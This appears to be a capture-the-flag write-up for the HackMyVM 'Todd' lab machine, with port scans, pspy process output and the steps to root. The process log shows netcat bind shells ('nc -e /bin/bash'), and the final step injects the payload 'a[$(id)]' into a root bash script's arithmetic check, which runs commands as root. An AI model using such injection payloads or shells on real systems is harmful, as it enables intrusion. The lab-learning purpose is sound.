---
date: 2025-04-01T20:45:55+08:00
title : 'HackMyVM-Todd'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.31.178 -o nmapscan/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-01 08:48 EDT
Nmap scan report for todd (192.168.31.178)
Host is up (0.024s latency).
Not shown: 65522 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
3729/tcp  open  fksp-audit
7066/tcp  open  unknown
11439/tcp open  unknown
18096/tcp open  unknown
18477/tcp open  unknown
20284/tcp open  unknown
21703/tcp open  unknown
28774/tcp open  unknown
28775/tcp open  unknown
28836/tcp open  unknown
28951/tcp open  unknown
MAC Address: 08:00:27:BD:80:41 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 12.45 seconds

$ nmap -p- 192.168.31.178 -o nmapscan/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-01 08:49 EDT
Nmap scan report for todd (192.168.31.178)
Host is up (0.0034s latency).
Not shown: 65524 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
7066/tcp  open  unknown
9404/tcp  open  unknown
13903/tcp open  unknown
21711/tcp open  unknown
24395/tcp open  unknown
25890/tcp open  unknown
26959/tcp open  unknown
27916/tcp open  unknown
28836/tcp open  unknown
MAC Address: 08:00:27:BD:80:41 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 14.15 seconds
```

发现开放的端口在变化，但是 7066 没有变化，我们先尝试连接 7066 端口试一下

```text
$ nc 192.168.31.178 7066
id
uid=1000(todd) gid=1000(todd) groups=1000(todd

(remote) todd@todd:/home/todd$ cat user.txt
Todd{eb93009a2719640de486c4f68daf62ec}

todd@todd:/var/www/html/tools$ ./pspy64
pspy - version: v1.2.1 - Commit SHA: f9e6a1590a4312b9faa093d8dc84e19567977a6d


     ██▓███    ██████  ██▓███ ▓██   ██▓
    ▓██░  ██▒▒██    ▒ ▓██░  ██▒▒██  ██▒
    ▓██░ ██▓▒░ ▓██▄   ▓██░ ██▓▒ ▒██ ██░
    ▒██▄█▓▒ ▒  ▒   ██▒▒██▄█▓▒ ▒ ░ ▐██▓░
    ▒██▒ ░  ░▒██████▒▒▒██▒ ░  ░ ░ ██▒▓░
    ▒▓▒░ ░  ░▒ ▒▓▒ ▒ ░▒▓▒░ ░  ░  ██▒▒▒
    ░▒ ░     ░ ░▒  ░ ░░▒ ░     ▓██ ░▒░
    ░░       ░  ░  ░  ░░       ▒ ▒ ░░
                   ░           ░ ░
                               ░ ░

Config: Printing events (colored=true): processes=true | file-system-events=false ||| Scanning for processes every 100ms and on inotify events ||| Watching directories: [/usr /tmp /etc /home /var /opt] (recursive) | [] (non-recursive)
Draining file system events due to startup...
done
2025/04/01 08:59:14 CMD: UID=1000  PID=946    | ./pspy64
2025/04/01 08:59:14 CMD: UID=1000  PID=939    | bash
2025/04/01 08:59:14 CMD: UID=1000  PID=935    | -sh
2025/04/01 08:59:14 CMD: UID=1000  PID=934    | sshd: todd@pts/1
2025/04/01 08:59:14 CMD: UID=0     PID=928    | sshd: todd [priv]
2025/04/01 08:59:14 CMD: UID=1000  PID=863    | bash
2025/04/01 08:59:14 CMD: UID=1000  PID=859    | -sh
2025/04/01 08:59:14 CMD: UID=1000  PID=858    | sshd: todd@pts/0
2025/04/01 08:59:14 CMD: UID=1000  PID=850    | (sd-pam)
2025/04/01 08:59:14 CMD: UID=1000  PID=849    | /lib/systemd/systemd --user
2025/04/01 08:59:14 CMD: UID=0     PID=846    | sshd: todd [priv]
2025/04/01 08:59:14 CMD: UID=1000  PID=842    | nc -e /opt/fake_ssh -lp 8184
2025/04/01 08:59:14 CMD: UID=0     PID=841    | sudo -u todd nc -e /opt/fake_ssh -lp 8184
2025/04/01 08:59:14 CMD: UID=0     PID=840    | /bin/bash /opt/create_nc.sh
2025/04/01 08:59:14 CMD: UID=1000  PID=839    | nc -e /opt/fake_ssh -lp 11505
2025/04/01 08:59:14 CMD: UID=0     PID=838    | sudo -u todd nc -e /opt/fake_ssh -lp 11505
2025/04/01 08:59:14 CMD: UID=0     PID=836    | /bin/bash /opt/create_nc.sh
2025/04/01 08:59:14 CMD: UID=1000  PID=835    | nc -e /opt/fake_ssh -lp 4674
2025/04/01 08:59:14 CMD: UID=0     PID=834    | sudo -u todd nc -e /opt/fake_ssh -lp 4674
2025/04/01 08:59:14 CMD: UID=0     PID=832    | /bin/bash /opt/create_nc.sh
2025/04/01 08:59:14 CMD: UID=1000  PID=831    | nc -e /opt/fake_ssh -lp 25020
2025/04/01 08:59:14 CMD: UID=0     PID=830    | sudo -u todd nc -e /opt/fake_ssh -lp 25020
2025/04/01 08:59:14 CMD: UID=0     PID=828    | /bin/bash /opt/create_nc.sh
2025/04/01 08:59:14 CMD: UID=1000  PID=827    | nc -e /opt/fake_ssh -lp 3855
2025/04/01 08:59:14 CMD: UID=0     PID=826    | sudo -u todd nc -e /opt/fake_ssh -lp 3855
2025/04/01 08:59:14 CMD: UID=0     PID=824    | /bin/bash /opt/create_nc.sh
2025/04/01 08:59:14 CMD: UID=1000  PID=823    | nc -e /opt/fake_ssh -lp 3412
2025/04/01 08:59:14 CMD: UID=0     PID=821    | sudo -u todd nc -e /opt/fake_ssh -lp 3412
2025/04/01 08:59:14 CMD: UID=0     PID=819    | /bin/bash /opt/create_nc.sh
2025/04/01 08:59:14 CMD: UID=1000  PID=818    | nc -e /opt/fake_ssh -lp 3396
2025/04/01 08:59:14 CMD: UID=0     PID=817    | sudo -u todd nc -e /opt/fake_ssh -lp 3396
2025/04/01 08:59:14 CMD: UID=0     PID=815    | /bin/bash /opt/create_nc.sh
2025/04/01 08:59:14 CMD: UID=1000  PID=814    | nc -e /opt/fake_ssh -lp 15238
2025/04/01 08:59:14 CMD: UID=0     PID=813    | sudo -u todd nc -e /opt/fake_ssh -lp 15238
2025/04/01 08:59:14 CMD: UID=0     PID=811    | /bin/bash /opt/create_nc.sh
2025/04/01 08:59:14 CMD: UID=1000  PID=810    | nc -e /opt/fake_ssh -lp 10215
2025/04/01 08:59:14 CMD: UID=0     PID=809    | sudo -u todd nc -e /opt/fake_ssh -lp 10215
2025/04/01 08:59:14 CMD: UID=0     PID=807    | /bin/bash /opt/create_nc.sh
2025/04/01 08:59:14 CMD: UID=1000  PID=806    | nc -e /bin/bash -lp 7066
2025/04/01 08:59:14 CMD: UID=1000  PID=805    | nc -e /opt/fake_ssh -lp 21579
2025/04/01 08:59:14 CMD: UID=0     PID=804    | sudo -u todd nc -e /bin/bash -lp 7066
2025/04/01 08:59:14 CMD: UID=0     PID=803    | /bin/bash /opt/create_nc2.sh
2025/04/01 08:59:14 CMD: UID=0     PID=802    | sudo -u todd nc -e /opt/fake_ssh -lp 21579
2025/04/01 08:59:14 CMD: UID=0     PID=800    | /bin/bash /opt/create_nc.sh
2025/04/01 08:59:14 CMD: UID=33    PID=386    | /usr/sbin/apache2 -k start
2025/04/01 08:59:14 CMD: UID=33    PID=385    | /usr/sbin/apache2 -k start
2025/04/01 08:59:14 CMD: UID=0     PID=381    | /usr/sbin/apache2 -k start
2025/04/01 08:59:14 CMD: UID=0     PID=349    | /usr/sbin/sshd -D
2025/04/01 08:59:14 CMD: UID=0     PID=331    | /sbin/agetty -o -p -- \u --noclear tty1 linux
2025/04/01 08:59:14 CMD: UID=0     PID=328    | /lib/systemd/systemd-logind
2025/04/01 08:59:14 CMD: UID=0     PID=325    | /usr/sbin/cron -f
2025/04/01 08:59:14 CMD: UID=104   PID=324    | /usr/bin/dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only
2025/04/01 08:59:14 CMD: UID=0     PID=322    | /usr/sbin/rsyslogd -n -iNONE
2025/04/01 08:59:14 CMD: UID=0     PID=320    | /sbin/dhclient -4 -v -i -pf /run/dhclient.enp0s3.pid -lf /var/lib/dhcp/dhclient.enp0s3.leases -I -df /var/lib/dhcp/dhclient6.enp0s3.leases enp0s3
2025/04/01 08:59:14 CMD: UID=0     PID=306    |
2025/04/01 08:59:14 CMD: UID=0     PID=305    |
2025/04/01 08:59:14 CMD: UID=101   PID=258    | /lib/systemd/systemd-timesyncd
2025/04/01 08:59:14 CMD: UID=0     PID=239    | /lib/systemd/systemd-udevd
2025/04/01 08:59:14 CMD: UID=0     PID=219    | /lib/systemd/systemd-journald
...

todd@todd:/srv$ cat /srv/guess_and_check.sh
#!/bin/bash

cat << EOF
                                   .     **
                                *           *.
                                              ,*
                                                 *,
                         ,                         ,*
                      .,                              *,
                    /                                    *
                 ,*                                        *,
               /.                                            .*.
             *                                                  **
             ,*                                               ,*
                **                                          *.
                   **                                    **.
                     ,*                                **
                        *,                          ,*
                           *                      **
                             *,                .*
                                *.           **
                                  **      ,*,
                                     ** *,     HackMyVM
EOF


# check this script used by human
a=$((RANDOM%1000))
echo "Please Input [$a]"

echo "[+] Check this script used by human."
echo "[+] Please Input Correct Number:"
read -p ">>>" input_number

[[ $input_number -ne "$a" ]] && exit 1

sleep 0.2
true_file="/tmp/$((RANDOM%1000))"
sleep 1
false_file="/tmp/$((RANDOM%1000))"

[[ -f "$true_file" ]] && [[ ! -f "$false_file" ]] && cat /root/.cred || exit 2
```

shell 语言的一些特性，如果我们传入一个

```text
todd@todd:~$ sudo /bin/bash /srv/guess_and_check.sh
                                   .     **
                                *           *.
                                              ,*
                                                 *,
                         ,                         ,*
                      .,                              *,
                    /                                    *
                 ,*                                        *,
               /.                                            .*.
             *                                                  **
             ,*                                               ,*
                **                                          *.
                   **                                    **.
                     ,*                                **
                        *,                          ,*
                           *                      **
                             *,                .*
                                *.           **
                                  **      ,*,
                                     ** *,     HackMyVM
Please Input [949]
[+] Check this script used by human.
[+] Please Input Correct Number:
>>>a[$(id)]
/srv/guess_and_check.sh: line 35: uid=0(root) gid=0(root) groups=0(root): syntax error in expression (error token is "(root) gid=0(root) groups=0(root)")
```
